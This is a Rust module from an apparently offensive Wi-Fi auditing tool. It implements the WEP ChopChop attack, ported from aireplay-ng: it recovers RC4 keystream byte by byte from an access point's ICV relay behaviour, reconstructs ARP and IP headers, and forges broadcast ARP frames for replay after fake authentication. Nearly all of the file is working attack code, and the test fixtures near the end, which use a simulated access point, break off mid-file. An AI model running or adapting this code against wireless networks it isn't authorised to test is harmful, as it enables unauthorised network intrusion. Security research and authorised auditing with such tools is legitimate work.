//! WEP ChopChop attack (`aireplay-ng -4`) (`campaigns/wep/chopchop.py`): M6.
//!
//! Decrypts a captured frame byte-by-byte using the AP's ICV check, no key:
//! chop the last byte, guess its plaintext (≤256), fix the ICV
//! (`protocol::wep::chop_last_byte_and_fixup`, CRC32 is linear), re-header to a
//! data frame from us, send. The AP relays the shortened frame IFF the guess
//! was right. Walk backwards recovering one keystream byte per accepted guess
//! → enough keystream to forge a broadcast ARP → hand to replay.
//!
//! IDENTITY-BY-CONSTRUCTION (ported from aireplay-ng's do_attack_chopchop, the
//! ground truth): we do NOT infer which guess the AP accepted from "which
//! frame we sent" or "which relay came first". That inference is what made
//! sibling-BSS echoes and multi-relay APs ambiguous. Instead, like aireplay,
//! we **stamp the guess value into the destination MAC** of every candidate
//! (DA = `FF:rr:rr:rr:rr:GUESS`, with a sentinel bit in byte 1), blast all 256
//! guesses in a rolling stream, and **read the accepted guess straight back
//! out of the AP's relayed frame** (`guess = relay Addr1[5]`). The relay
//! carries its own identity, so guess order is irrelevant, duplicate echoes
//! resolve to the same byte, and a multi-relay AP can't confuse us. No DFS,
//! no "first is truth."
//!
//! The sentinel (guess 256) is a deliberately bad-ICV frame: if the AP relays
//! it, the AP doesn't discard invalid-ICV frames and chopchop can't work: we
//! say so rather than failing silently (aireplay-ng.c, the `h80211[5] & 1`
//! check).
//!
//! Keystream recovery (the offline-testable core): the keystream is fixed per
//! IV, so each accepted guess gives ks[i] = body[i] XOR guess, recovered
//! end-inward. We chop to the AP's drop-short wall, then reconstruct the
//! hidden head from known structure, confirmed offline against the captured
//! frame's OWN ICV, no AP round-trip (aireplay-ng's header_rec):
//!   - ARP: LLC/SNAP + ARP-request header is known through byte 15. A wall one
//!     byte into the (unknown) sender MAC has that single byte recovered from
//!     the AP.
//!   - IP (any broadcast IP datagram): LLC/SNAP + IP version/IHL + TOS +
//!     total-length cover bytes 0..11: version/IHL and TOS are brute-forced
//!     (16×256), total-length is computed from the frame size, all confirmed
//!     by the CRC. This needs the AP to relay down to a <=12-byte cipher; a
//!     deeper wall hides genuinely-unknown IP fields (id / flags / TTL / …) we
//!     can't derive.
//!
//! Either way the output is a forged broadcast ARP (we only need ~40 keystream
//! bytes for the IV) handed to replay, the seed type only changes how the head
//! is recovered.
//!
//! Lifecycle: start/stop/state, on_forged_arp, keep-retrying. The campaign
//! pauses replay before running this and resumes it on success with the forged
//! ARP.
//!
//! Typed differences (plan §41.9): the baseline's asyncio task becomes the
//! blocking [`WepChopChop::run`] on the campaign thread; the relay-read state
//! (tag, accepted guess, sentinel flag) lives behind an `Arc<Mutex<..>>`
//! because the Phase 6 RX thread delivers into it; the live-AP probe is the
//! injectable [`ChopProbe`] (the baseline's `probe` kwarg — its tests inject a
//! simulated AP the same way); and `chop_last_byte_and_fixup` errors (only
//! reachable below the 5-byte floor the walk never hits) degrade to an
//! unfixed-truncated candidate the AP drops, instead of the baseline's
//! exception.

use std::collections::BTreeMap;
use std::collections::BTreeSet;
use std::sync::Arc;
use std::sync::Mutex;
use std::thread;
use std::time::{Duration, Instant};

use wifit3_crypto::crc32;
use wifit3_crypto::dh::os_random;
use wifit3_protocol::mac::{header_len, str_to_mac};
use wifit3_protocol::packet::Packet;
use wifit3_protocol::wep::{CRC32_RESIDUE, arp_request_plaintext, chop_last_byte_and_fixup, icv};
use wifit3_types::models::AccessPoint;
use wifit3_wireless::radio::RadioInterface;

use crate::campaign::LogSink;
use crate::treelog;
use crate::wep::WepStore;
use crate::wep::fake_auth::WepFakeAuth;

const BROADCAST: [u8; 6] = [0xff; 6];
/// Known plaintext prefix of a broadcast ARP REQUEST: LLC/SNAP (6) + ethertype
/// 0x0806 (2) + ARP htype/ptype/hlen/plen/op-request (8) = 16 bytes.
/// ks[0..15] = cipher[0..15] XOR this, so we don't chop them (and don't shrink
/// the frame to a too-short-to-relay size).
const KNOWN_ARP16: [u8; 16] = [
    0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x08, 0x06, 0x00, 0x01, 0x08, 0x00, 0x06, 0x04, 0x00, 0x01,
];
/// LLC/SNAP header (always-known plaintext for ANY 802.11 data frame); the
/// next 2 bytes are the ethertype (0x0806 ARP / 0x0800 IP) that says what
/// follows.
const KNOWN_SNAP: [u8; 6] = [0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00];
const ETHERTYPE_IP: [u8; 2] = [0x08, 0x00];
/// Stop chopping once only SNAP+ethertype (bytes 0..7) would remain, that's
/// always-known structure, nothing to gain by chopping into it.
const CHOP_FLOOR: usize = 8;
/// Skip long ciphers: chop is ~2s/byte, an ARP seed is ~40B.
const CHOP_PACKET_MAX_LEN: usize = 50;
/// IP header reconstruction (aireplay's header_rec) covers bytes 0..11 only:
/// SNAP + IP version/IHL + TOS + total-length. A wall deeper than this would
/// hide genuinely-unknown IP fields (id / flags / TTL / …) we can't derive, so
/// an IP seed is usable only when the AP relays down to a <=12-byte cipher.
const IP_MAX_WALL: usize = 12;
/// Sentinel "guess": not a byte value (0..255) but a flag meaning the AP
/// relayed a deliberately-bad-ICV frame (→ AP isn't vulnerable).
pub const SENTINEL: u16 = 256;
/// Rolling-send spacing.
const DEFAULT_SEND_INTERVAL: Duration = Duration::from_millis(3);
/// After a full 256-guess sweep, wait this long for trailing relays.
const DEFAULT_DRAIN: Duration = Duration::from_millis(50);
/// A position with no relay across this many sweeps is the drop-short wall.
const MAX_SWEEPS: usize = 3;
/// Progress-log throttle.
const HEARTBEAT: Duration = Duration::from_secs(5);
/// The AP stops relaying once frames get too short, so the last keystream
/// byte just above the known prefix can be unreachable by chopping. We
/// brute-force a gap this small with FULL-length forged frames (above the
/// wall): 1 byte = 256 tagged candidates, the valid one relays.
const MAX_BRUTE_BYTES: usize = 1;
/// The default forged-ARP identities (the baseline's constructor defaults).
const DEFAULT_SENDER_IP: [u8; 4] = [192, 168, 1, 123];
const DEFAULT_TARGET_IP: [u8; 4] = [192, 168, 1, 1];

/// The chop daemon's phase (the baseline's state strings, typed).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ChopState {
    #[default]
    Idle,
    WaitingAuth,
    Seeding,
    Chopping,
    Success,
}

/// The live-AP probe: chop `body`'s last byte and return the guess the AP
/// relayed — `Some(0..=255)` accepted, [`SENTINEL`] if the AP relayed the
/// bad-ICV frame, `None` if nothing relayed (the drop-short wall). Injectable
/// so the byte-walk is unit-testable offline (the baseline's `probe` kwarg).
pub type ChopProbe = Box<dyn FnMut(&[u8]) -> Option<u16> + Send>;

/// Receives the forged broadcast ARP on success (the baseline's
/// `on_forged_arp` callback).
pub type ForgedArpHandler = Box<dyn FnMut(Vec<u8>) + Send>;

/// The state the RX callback and the campaign thread share.
#[derive(Debug, Default)]
struct ChopRx {
    active: bool,
    /// The 4-byte multicast tag stamped into every candidate's DA this
    /// position.
    cur_tag: [u8; 4],
    relayed_guess: Option<u8>,
    sentinel_relayed: bool,
}

/// ChopChop daemon: chop a captured ARP byte-by-byte against the AP's relay →
/// recover keystream → forge a broadcast ARP → hand to replay.
pub struct WepChopChop {
    bssid: String,
    bssid_bytes: [u8; 6],
    source_mac: [u8; 6],
    sender_ip: [u8; 4],
    target_ip: [u8; 4],
    log: Option<LogSink>,
    probe: Option<ChopProbe>,
    on_forged_arp: ForgedArpHandler,

    state: ChopState,
    tried: BTreeSet<Vec<u8>>,
    bytes_done: usize,
    bytes_total: usize,

    // Current chop target's IV + KeyID + cipher.
    cur_iv: Vec<u8>,
    cur_keyid: u8,
    #[allow(dead_code)] // parity with the baseline's stored target cipher
    cur_cipher: Vec<u8>,

    // Pacing (tests zero these).
    send_interval: Duration,
    drain: Duration,

    last_heartbeat: Instant,
    inner: Arc<Mutex<ChopRx>>,
    subscription: Option<u64>,
}

impl WepChopChop {
    pub fn new(
        target: AccessPoint,
        source_mac: [u8; 6],
        on_forged_arp: ForgedArpHandler,
        probe: Option<ChopProbe>,
        log: Option<LogSink>,
    ) -> Self {
        let bssid = target.bssid.to_string();
        let bssid_bytes = str_to_mac(&bssid).expect("target bssid");
        Self {
            bssid,
            bssid_bytes,
            source_mac,
            sender_ip: DEFAULT_SENDER_IP,
            target_ip: DEFAULT_TARGET_IP,
            log,
            probe,
            on_forged_arp,
            state: ChopState::Idle,
            tried: BTreeSet::new(),
            bytes_done: 0,
            bytes_total: 0,
            cur_iv: Vec::new(),
            cur_keyid: 0,
            cur_cipher: Vec::new(),
            send_interval: DEFAULT_SEND_INTERVAL,
            drain: DEFAULT_DRAIN,
            last_heartbeat: Instant::now(),
            inner: Arc::new(Mutex::new(ChopRx::default())),
            subscription: None,
        }
    }

    // ---- Lifecycle ----------------------------------------------------------

    /// Arm the daemon: the relay-read RX watcher. The loop itself is
    /// [`WepChopChop::run`] on the campaign thread (the baseline's asyncio
    /// task).
    pub fn start(&mut self, iface: &mut dyn RadioInterface) {
        {
            let mut inner = self.inner.lock().unwrap();
            if inner.active {
                return;
            }
            inner.active = true;
        }
        let state = Arc::clone(&self.inner);
        let source_mac = self.source_mac;
        let id = iface
            .register_rx_callback(Arc::new(move |pkt: Packet| rx_relay(&state, source_mac, pkt)));
        self.subscription = Some(id);
        tracing::info!(
            "[WEP-Chop] Started on {} as {}",
            self.bssid,
            self.source_mac.iter().map(|b| format!("{b:02x}")).collect::<String>()
        );
    }

    /// Ask the loop to wind down (no iface needed: the campaign thread owns
    /// it while `run` borrows it).
    pub fn request_stop(&self) {
        self.inner.lock().unwrap().active = false;
    }

    /// Tear down the RX watcher.
    pub fn stop(&mut self, iface: &mut dyn RadioInterface) {
        {
            let mut inner = self.inner.lock().unwrap();
            if !inner.active {
                return;
            }
            inner.active = false;
            self.state = ChopState::Idle;
        }
        if let Some(id) = self.subscription.take() {
            iface.unregister_rx_callback(id);
        }
        tracing::info!("[WEP-Chop] Stopped ({} bytes recovered).", self.bytes_done);
    }

    pub fn is_active(&self) -> bool {
        self.inner.lock().unwrap().active
    }

    pub fn state(&self) -> ChopState {
        self.state
    }

    pub fn progress(&self) -> (usize, usize) {
        (self.bytes_done, self.bytes_total)
    }

    // ---- Seed selection -----------------------------------------------------

    /// (iv, keyid, cipher) from a captured broadcast WEP frame, or None.
    fn wep_body(captured: &[u8]) -> Option<([u8; 3], u8, &[u8])> {
        if captured.len() < 28 {
            return None;
        }
        let hdr = header_len(captured[0], captured[1]);
        let body = &captured[hdr..];
        if body.len() < 44 {
            return None; // need IV+KeyID + >=40B cipher (ARP)
        }
        Some(([body[0], body[1], body[2]], body[3], &body[4..]))
    }

    /// Choose a not-yet-stalled captured broadcast data frame to chop.
    fn pick_target(&mut self, store: &dyn WepStore) -> Option<Vec<u8>> {
        for raw in store.chop_candidates(&self.bssid).into_iter().rev() {
            let Some((iv, keyid, cipher)) = Self::wep_body(&raw) else {
                continue;
            };
            if self.tried.contains(iv.as_slice()) {
                continue;
            }
            if cipher.len() > CHOP_PACKET_MAX_LEN {
                continue;
            }
            self.cur_iv = iv.to_vec();
            self.cur_keyid = keyid;
            self.cur_cipher = cipher.to_vec();
            self.bytes_done = 0;
            self.bytes_total = cipher.len() - CHOP_FLOOR;
            self.log_line(treelog::branch(&format!(
                "[cyan bold]ChopChop[/]: forging an ARP [dim]({} B cipher, ~{} B to recover)[/dim]",
                cipher.len(),
                self.bytes_total
            )));
            return Some(cipher.to_vec());
        }
        None
    }

    // ---- The byte-walk: linear, identity read from each relay ---------------

    /// Chop `cipher` down to the AP's drop-short wall then reconstruct the
    /// hidden head from known structure (ARP or IP), verified against the
    /// captured frame's own CRC, and forge a broadcast ARP from the recovered
    /// keystream. Returns the ARP, or None.
    pub fn chop_and_forge(
        &mut self,
        cipher: &[u8],
        iface: &mut dyn RadioInterface,
        fake_auth: &mut WepFakeAuth,
    ) -> Option<Vec<u8>> {
        let full_len = cipher.len();
        if full_len < 40 {
            return None; // need >=40 ks bytes to forge the ARP
        }
        let mut body = cipher.to_vec();
        let mut ks_map: BTreeMap<usize, u8> = BTreeMap::new();

        // Chop from the end until the drop-short wall.
        while self.is_active() && body.len() > CHOP_FLOOR {
            self.bytes_done = self.bytes_done.max(full_len - body.len());
            self.maybe_heartbeat();
            let guess = if let Some(probe) = &mut self.probe {
                probe(&body)
            } else {
                self.hw_probe(&body, iface, fake_auth)
            };
            if guess == Some(SENTINEL) {
                self.log_line(treelog::branch(&format!(
                    "{} [dim](AP forwards bad-ICV frames)[/dim]",
                    treelog::on_orange("ChopChop failed")
                )));
                return None;
            }
            let Some(guess) = guess else {
                break; // the drop-short wall
            };
            let pos = body.len() - 1;
            ks_map.insert(pos, body[pos] ^ guess as u8);
            body = chop_last_byte_and_fixup(&body, guess as u8)
                .unwrap_or_else(|_| body[..body.len() - 1].to_vec());
        }

        if !self.is_active() {
            return None;
        }
        let ks = self.recover_head(cipher, &ks_map, body.len(), iface, fake_auth)?;
        Some(self.forge_arp(&ks))
    }

    // ---- Live-AP probe: tag the guess, read it back from the relay ----------

    /// Destination MAC carrying the guess (aireplay's trick): FF (multicast,
    /// so the AP floods the relay onto the air) : 3 random bytes (fixed for
    /// this position) : guess. Byte-1 LSB = "real guess" (0 for the sentinel),
    /// so we can tell a relayed bad-ICV sentinel from a real accepted byte.
    fn tagged_da(&self, guess: u16) -> [u8; 6] {
        let inner = self.inner.lock().unwrap();
        let tag = inner.cur_tag;
        let b1 = (tag[0] & 0xfe) | u8::from(guess != SENTINEL);
        [0xff, b1, tag[1], tag[2], tag[3], (guess & 0xff) as u8]
    }

    /// Re-header a (chopped/forged) cipher to a ToDS data frame from us with
    /// destination `da`, reusing the chop target's IV + KeyID.
    fn forge_frame(&self, body_cipher: &[u8], da: &[u8; 6]) -> Vec<u8> {
        let mut frame = vec![0x08, 0x41, 0x00, 0x00]; // Data, ToDS=1, Protected=1
        frame.extend_from_slice(&self.bssid_bytes);
        frame.extend_from_slice(&self.source_mac);
        frame.extend_from_slice(da);
        frame.extend_from_slice(&[0x00, 0x00]);
        frame.extend_from_slice(&self.cur_iv);
        frame.push(self.cur_keyid);
        frame.extend_from_slice(body_cipher);
        frame
    }

    fn send_tagged(&self, body_cipher: &[u8], guess: u16, iface: &mut dyn RadioInterface) {
        let da = self.tagged_da(guess);
        let frame = self.forge_frame(body_cipher, &da);
        if let Err(error) = iface.send_no_wait(&frame) {
            tracing::error!("[WEP-Chop] failed to send guess frame: {error}");
        }
    }

    /// Don't burn guesses while de-associated: (lazily) authenticate first;
    /// ensure_associated() retries internally before giving up.
    fn await_assoc(&self, iface: &mut dyn RadioInterface, fake_auth: &mut WepFakeAuth) -> bool {
        self.is_active() && fake_auth.ensure_associated(iface)
    }

    /// Blast a rolling stream of guess-tagged frames and return the guess
    /// read back from the AP's relay (or [`SENTINEL`] / None).
    fn sweep_for_relay(
        &mut self,
        candidate: &mut dyn FnMut(u16) -> Vec<u8>,
        iface: &mut dyn RadioInterface,
        fake_auth: &mut WepFakeAuth,
    ) -> Option<u16> {
        {
            let mut inner = self.inner.lock().unwrap();
            inner.cur_tag = os_random(4).expect("random tag").try_into().expect("4 bytes");
            inner.relayed_guess = None;
            inner.sentinel_relayed = false;
        }
        for _sweep in 0..MAX_SWEEPS {
            if !self.await_assoc(iface, fake_auth) {
                return None;
            }
            // One sentinel per sweep: truncate without fixing the ICV → invalid.
            self.send_tagged(&candidate(SENTINEL), SENTINEL, iface);
            for guess in 0..=255u16 {
                if !self.is_active() {
                    return None;
                }
                if let Some(verdict) = self.relay_verdict() {
                    return Some(verdict);
                }
                self.send_tagged(&candidate(guess), guess, iface);
                thread::sleep(self.send_interval);
            }
            thread::sleep(self.drain); // let trailing relays land
            if let Some(verdict) = self.relay_verdict() {
                return Some(verdict);
            }
        }
        None
    }

    /// The relay's verdict so far (sentinel first: a bad-ICV relay ends the
    /// attack), computed under one lock so the two flags stay consistent.
    fn relay_verdict(&self) -> Option<u16> {
        let inner = self.inner.lock().unwrap();
        if inner.sentinel_relayed {
            return Some(SENTINEL);
        }
        inner.relayed_guess.map(|guess| guess as u16)
    }

    /// Chop `body`'s last byte against the live AP: the candidate for guess g
    /// is the chopped+ICV-fixed frame (the sentinel is the truncated frame
    /// WITHOUT the fixup → bad ICV).
    fn hw_probe(
        &mut self,
        body: &[u8],
        iface: &mut dyn RadioInterface,
        fake_auth: &mut WepFakeAuth,
    ) -> Option<u16> {
        let body = body.to_vec();
        let mut candidate = |guess: u16| -> Vec<u8> {
            if guess == SENTINEL {
                body[..body.len() - 1].to_vec() // no fixup → invalid ICV
            } else {
                chop_last_byte_and_fixup(&body, guess as u8)
                    .unwrap_or_else(|_| body[..body.len() - 1].to_vec())
            }
        };
        self.sweep_for_relay(&mut candidate, iface, fake_auth)
    }

    // ---- Main loop ----------------------------------------------------------

    /// The blocking `_loop`: run on the campaign thread until
    /// [`WepChopChop::request_stop`], `stop`, or a successful handoff (which
    /// returns on its own, like the baseline's task completion).
    pub fn run(
        &mut self,
        iface: &mut dyn RadioInterface,
        fake_auth: &mut WepFakeAuth,
        store: &dyn WepStore,
        stop: &std::sync::atomic::AtomicBool,
    ) {
        while self.is_active() && !stop.load(std::sync::atomic::Ordering::SeqCst) {
            // Find a seed FIRST: only then is it worth authenticating (lazy
            // fake-auth; no presence with nothing to chop).
            let Some(cipher) = self.pick_target(store) else {
                self.set_state(ChopState::Seeding);
                thread::sleep(Duration::from_millis(300));
                self.maybe_heartbeat();
                continue;
            };
            // We have a seed: (lazily) associate before chopping.
            if !self.await_assoc(iface, fake_auth) {
                self.set_state(ChopState::WaitingAuth);
                thread::sleep(Duration::from_millis(300));
                continue;
            }

            self.set_state(ChopState::Chopping);
            let forged = self.chop_and_forge(&cipher, iface, fake_auth);
            if !self.is_active() {
                return;
            }
            match forged {
                None => {
                    // The wall left an un-brute-forceable gap, the AP went
                    // quiet, or it isn't vulnerable: blacklist this seed, try
                    // another. Keep retrying (never auto-stop), per the design.
                    self.log_line(treelog::branch(&format!(
                        "{} [dim](trying another)[/dim]",
                        treelog::on_orange("Seed failed")
                    )));
                    if !self.cur_iv.is_empty() {
                        self.tried.insert(self.cur_iv.clone());
                    }
                }
                Some(forged) => {
                    self.succeed(forged, iface);
                    return;
                }
            }
        }
    }

    /// Reconstruct the keystream for the hidden head [0..wall_l-1] (the bytes
    /// below the AP's drop-short wall) from known frame structure, confirmed
    /// against the captured frame's OWN ICV, no AP needed for the
    /// verification (aireplay-ng's header_rec). Returns the full keystream,
    /// or None.
    ///
    /// Two shapes (try ARP, then IP):
    ///   - ARP: LLC/SNAP + ARP-request header is known through byte 15. If the
    ///     wall sits one byte into the (unknown) sender MAC, that single byte
    ///     is recovered from the AP (it's real data, not derivable).
    ///   - IP: LLC/SNAP + IP version/IHL + TOS + total-length cover bytes
    ///     0..11: version/IHL and TOS are brute-forced (16×256) and
    ///     total-length is computed from the frame size, all confirmed offline
    ///     by the CRC. Only viable when the wall is shallow (<=12); a deeper
    ///     wall hides genuinely-unknown IP fields.
    fn recover_head(
        &mut self,
        cipher: &[u8],
        ks_map: &BTreeMap<usize, u8>,
        wall_l: usize,
        iface: &mut dyn RadioInterface,
        fake_auth: &mut WepFakeAuth,
    ) -> Option<Vec<u8>> {
        let n = cipher.len();

        let ks_with = |head: &[u8]| -> Vec<u8> {
            let mut ks = vec![0u8; n];
            for (position, value) in ks_map {
                ks[*position] = *value;
            }
            for (index, plain) in head.iter().enumerate() {
                ks[index] = cipher[index] ^ plain;
            }
            ks
        };
        let crc_ok = |ks: &[u8]| -> bool {
            let plain: Vec<u8> = cipher.iter().zip(ks).map(|(c, k)| c ^ k).collect();
            crc32(&plain) == CRC32_RESIDUE
        };

        // ---- ARP (the common broadcast case) ----
        let nknown = KNOWN_ARP16.len();
        if wall_l <= nknown {
            let ks = ks_with(&KNOWN_ARP16[..wall_l]);
            if crc_ok(&ks) {
                return Some(ks);
            }
        } else if wall_l <= nknown + MAX_BRUTE_BYTES {
            // The wall left one genuinely-unknown byte (sender-MAC start)
            // between the known ARP header and the wall: recover it from the AP.
            let mut ks = ks_with(&KNOWN_ARP16);
            if let Some(ksb) = self.ap_brute_byte(&mut ks, nknown, iface, fake_auth) {
                ks[nknown] = ksb;
                if crc_ok(&ks) {
                    return Some(ks);
                }
            }
        }

        // ---- IP (any broadcast IP datagram): header reconstruction ----
        if wall_l <= IP_MAX_WALL {
            if wall_l > CHOP_FLOOR {
                self.log_line(treelog::branch(
                    "[cyan bold]ChopChop[/]: not an ARP, rebuilding the IP header",
                ));
            }
            let totlen = n - 12; // IP datagram length (see module notes)
            let mut base = Vec::with_capacity(12);
            base.extend_from_slice(&KNOWN_SNAP);
            base.extend_from_slice(&ETHERTYPE_IP); // bytes 0..7
            let vihl: Box<dyn Iterator<Item = u8>> =
                if wall_l > 8 { Box::new(0x40..0x50) } else { Box::new(std::iter::once(0x45)) };
            for vihl in vihl {
                let tos: Box<dyn Iterator<Item = u8>> = if wall_l > 9 {
                    Box::new((0..256u16).map(|value| value as u8))
                } else {
                    Box::new(std::iter::once(0x00))
                };
                for tos in tos {
                    let head = [vihl, tos, ((totlen >> 8) & 0xff) as u8, (totlen & 0xff) as u8];
                    let mut candidate_head = base.clone();
                    candidate_head.extend_from_slice(&head);
                    let ks = ks_with(&candidate_head[..wall_l]);
                    if crc_ok(&ks) {
                        return Some(ks);
                    }
                }
            }
        }
        None
    }

    /// Recover one genuinely-unknown keystream byte at position `p` from the
    /// AP: forge our (fully-known-plaintext) ARP, vary cipher[p] over 256
    /// tagged candidates, and read back the one that relays. `ks` must be
    /// known for every forged-ARP position except `p`.
    fn ap_brute_byte(
        &mut self,
        ks: &mut [u8],
        p: usize,
        iface: &mut dyn RadioInterface,
        fake_auth: &mut WepFakeAuth,
    ) -> Option<u8> {
        self.log_line(treelog::branch(
            "[cyan bold]ChopChop[/]: recovering the boundary byte [dim](256 forged ARPs)[/dim]",
        ));
        let plain = arp_request_plaintext(&self.source_mac, &self.sender_ip, &self.target_ip)
            .expect("valid ARP fields");
        let mut full = plain.clone();
        full.extend_from_slice(&icv(&plain)); // 40 B
        if p >= full.len() {
            return None;
        }
        let base: Vec<u8> = full.iter().zip(ks.iter()).map(|(f, k)| *f ^ *k).collect();
        let mut candidate = |guess: u16| -> Vec<u8> {
            let mut c = base.clone();
            if guess == SENTINEL {
                let last = c.len() - 1;
                c[last] ^= 0xff; // corrupt the ICV → AP must drop it
            } else {
                c[p] = guess as u8;
            }
            c
        };
        let accepted = self.sweep_for_relay(&mut candidate, iface, fake_auth)?;
        if accepted == SENTINEL {
            return None;
        }
        Some(full[p] ^ accepted as u8)
    }

    /// Forge a broadcast ARP request from us, encrypted with the keystream.
    fn forge_arp(&self, ks: &[u8]) -> Vec<u8> {
        let plain = arp_request_plaintext(&self.source_mac, &self.sender_ip, &self.target_ip)
            .expect("valid ARP fields");
        let mut full = plain.clone();
        full.extend_from_slice(&icv(&plain));
        let cipher: Vec<u8> = full.iter().zip(ks).map(|(p, k)| p ^ k).collect();
        self.forge_frame(&cipher, &BROADCAST)
    }

    fn succeed(&mut self, forged: Vec<u8>, iface: &mut dyn RadioInterface) {
        self.set_state(ChopState::Success);
        self.log_line(treelog::branch("[cyan bold]ChopChop[/]: [green]ARP forged[/green]"));
        // Immediate handoff (mirrors frag): stop, hand the forged ARP over.
        self.inner.lock().unwrap().active = false;
        if let Some(id) = self.subscription.take() {
            iface.unregister_rx_callback(id);
        }
        // The baseline logs a failed callback and continues; here a panic in
        // the handler is contained by the campaign driver like any campaign
        // panic (typed difference).
        (self.on_forged_arp)(forged);
    }

    // ---- Logging ------------------------------------------------------------

    fn set_state(&mut self, state: ChopState) {
        if state == ChopState::Seeding && self.state != ChopState::Seeding {
            self.log_line(treelog::branch(
                "[cyan bold]ChopChop[/]: waiting for an ARP or IP frame…",
            ));
        }
        self.state = state;
    }

    fn maybe_heartbeat(&mut self) {
        if self.last_heartbeat.elapsed() < HEARTBEAT {
            return;
        }
        self.last_heartbeat = Instant::now();
        if self.state == ChopState::Chopping {
            self.log_line(treelog::branch(&format!(
                "[cyan bold]ChopChop[/]: {}/{} bytes recovered",
                self.bytes_done, self.bytes_total
            )));
        }
    }

    fn log_line(&mut self, message: String) {
        if let Some(log) = &mut self.log {
            log(message);
        }
    }
}

/// Read the accepted guess out of the AP's relay: a Data + FromDS + Protected
/// frame whose Addr1 (RA) is the multicast tag we stamped. The guess is
/// Addr1[5]; Addr1[1] LSB distinguishes a real byte from a relayed
/// sentinel (bad-ICV) frame (the baseline's `_rx_cb`, running on the Phase 6
/// RX thread).
fn rx_relay(state: &Mutex<ChopRx>, source_mac: [u8; 6], pkt: Packet) {
    let mut inner = state.lock().unwrap();
    if !inner.active {
        return;
    }
    let frame = &pkt.base.raw;
    if frame.len() < 22 {
        return;
    }
    let (fc0, fc1) = (frame[0], frame[1]);
    if ((fc0 >> 2) & 0x03) != 2 || fc1 & 0x40 == 0 {
        return; // data + Protected
    }
    if fc1 & 0x02 == 0 || fc1 & 0x01 != 0 {
        return; // FromDS, not ToDS
    }
    // Addr1 (RA) == our stamped tag: FF : (byte1&0xFE) : tag[1] : tag[2] ...
    if frame[4] != 0xff {
        return;
    }
    if (frame[5] & 0xfe) != (inner.cur_tag[0] & 0xfe) {
        return;
    }
    if frame[6] != inner.cur_tag[1] || frame[7] != inner.cur_tag[2] || frame[8] != inner.cur_tag[3]
    {
        return;
    }
    if frame[16..22] != source_mac {
        return; // SA == us
    }
    if frame[5] & 0x01 == 0 {
        // sentinel relayed → AP keeps bad ICV
        inner.sentinel_relayed = true;
        return;
    }
    inner.relayed_guess = Some(frame[9]); // the accepted guess
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};

    use wifit3_crypto::wep::rc4_keystream;
    use wifit3_protocol::packet::{PacketBase, PacketBody};
    use wifit3_types::newtypes::{Bssid, Channel};
    use wifit3_wireless::radio::RxCallback;

    const OUR: [u8; 6] = [0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0xee];
    const BSSID: &str = "11:22:33:44:55:66";
    const BSSID_B: [u8; 6] = [0x11, 0x22, 0x33, 0x44, 0x55, 0x66];
    const KEY: [u8; 5] = *b"abcde";
    const IV: [u8; 3] = [0x11, 0x22, 0x33];

    // ---- fixtures (the baseline's _arp_cipher / _ip_cipher / _sim_probe) ------

    fn arp_cipher(sender_ip: [u8; 4], target_ip: [u8; 4]) -> Vec<u8> {
        let plain_pt = arp_request_plaintext(&OUR, &sender_ip, &target_ip).expect("ARP fields");
        let mut plain = plain_pt.clone();
        plain.extend_from_slice(&icv(&plain_pt)); // 36 + 4 = 40
        let mut key = IV.to_vec();
        key.extend_from_slice(&KEY);
        let ks = rc4_keystream(&key, plain.len());
        plain.iter().zip(&ks).map(|(p, k)| p ^ k).collect()
    }

    /// A captured broadcast IP datagram cipher: SNAP + ethertype 0x0800 + a
    /// well-formed IPv4 header (IHL=5, TOS=0) + payload. The IP total-length
    /// field equals (cipher_len - 12) by construction, exactly what header_rec
    /// computes, so the offline reconstruction can confirm it via the CRC.
    fn ip_cipher() -> Vec<u8> {
        let ip_len = 40usize; // 20 hdr + 20 payload
        let mut datagram = vec![
            0x45,
            0x00,
            ((ip_len >> 8) & 0xff) as u8,
            (ip_len & 0xff) as u8,
            0x12,
            0x34, // identification
            0x40,
            0x00, // flags/frag (DF)
            0x40,
            0x11, // TTL=64, proto=UDP
            0xab,
            0xcd, // header checksum (don't care here)
            10,
            0,
            0,
            5, // src IP
            10,
            0,
            0,
            255, // dst IP (a broadcast)
        ];
        datagram.extend(std::iter::repeat_n(0x00, ip_len - 20)); // 40 bytes total
        let mut plain = Vec::new();
        plain.extend_from_slice(&KNOWN_SNAP);
        plain.extend_from_slice(&ETHERTYPE_IP);
        plain.extend_from_slice(&datagram); // 8 + 40 = 48
        plain.extend_from_slice(&icv(&plain)); // 52
        let mut key = IV.to_vec();
        key.extend_from_slice(&KEY);
        let ks = rc4_keystream(&key, plain.len());
        plain.iter().zip(&ks).map(|(p, k)| p ^ k).collect() // n = 52 → totlen 40
    }

    /// Stand in for the live AP: return the (unique) guess whose chopped+fixed
    /// frame has a valid ICV, exactly the byte the AP would relay. None if
    /// none do.
    fn sim_probe() -> ChopProbe {
        Box::new(|body: &[u8]| -> Option<u16> {
            for guess in 0..=255u16 {
                let Ok(short) = chop_last_byte_and_fixup(body, guess as u8) else {
                    continue;
                };
                let mut key = IV.to_vec();
                key.extend_from_slice(&KEY);
                let kstream = rc4_keystream(&key, short.len());
                let plain: Vec<u8> = short.iter().zip(&kstream).map(|(c, k)| c ^ k).collect();
                if crc32(&plain) == CRC32_RESIDUE {
                    return Some(guess);
                }
            }
            None
        })
    }

    /// A raw-only Packet: the relay matcher reads `base.raw` alone (the
    /// baseline hands `_rx_cb` a SimpleNamespace(raw=...)).
    fn raw_packet(raw: Vec<u8>) -> Packet {
        Packet {
            base: PacketBase {
                type_label: "wep_data".to_string(),
                type_id: 2,
                subtype_id: 0,
                bssid: BSSID.to_string(),
                source: String::new(),
                dest: String::new(),
                to_ds: false,
                from_ds: true,
                rssi: -40,
                raw,
                ssid: None,
                ssid_bytes: None,
            },
            body: PacketBody::WepData { iv: None, cipher: None },
        }
    }

    fn target() -> AccessPoint {
        let mut ap = AccessPoint::new(Bssid::parse(BSSID).expect("bssid"));
        ap.channel = Channel::new(6);
        ap
    }

    fn collector() -> (Arc<Mutex<Vec<String>>>, LogSink) {
        let lines: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
        let sink_lines = lines.clone();
        (lines, Box::new(move |message| sink_lines.lock().unwrap().push(message)))
    }

    /// A bare daemon wired to a simulated AP probe (the baseline's `_daemon`).
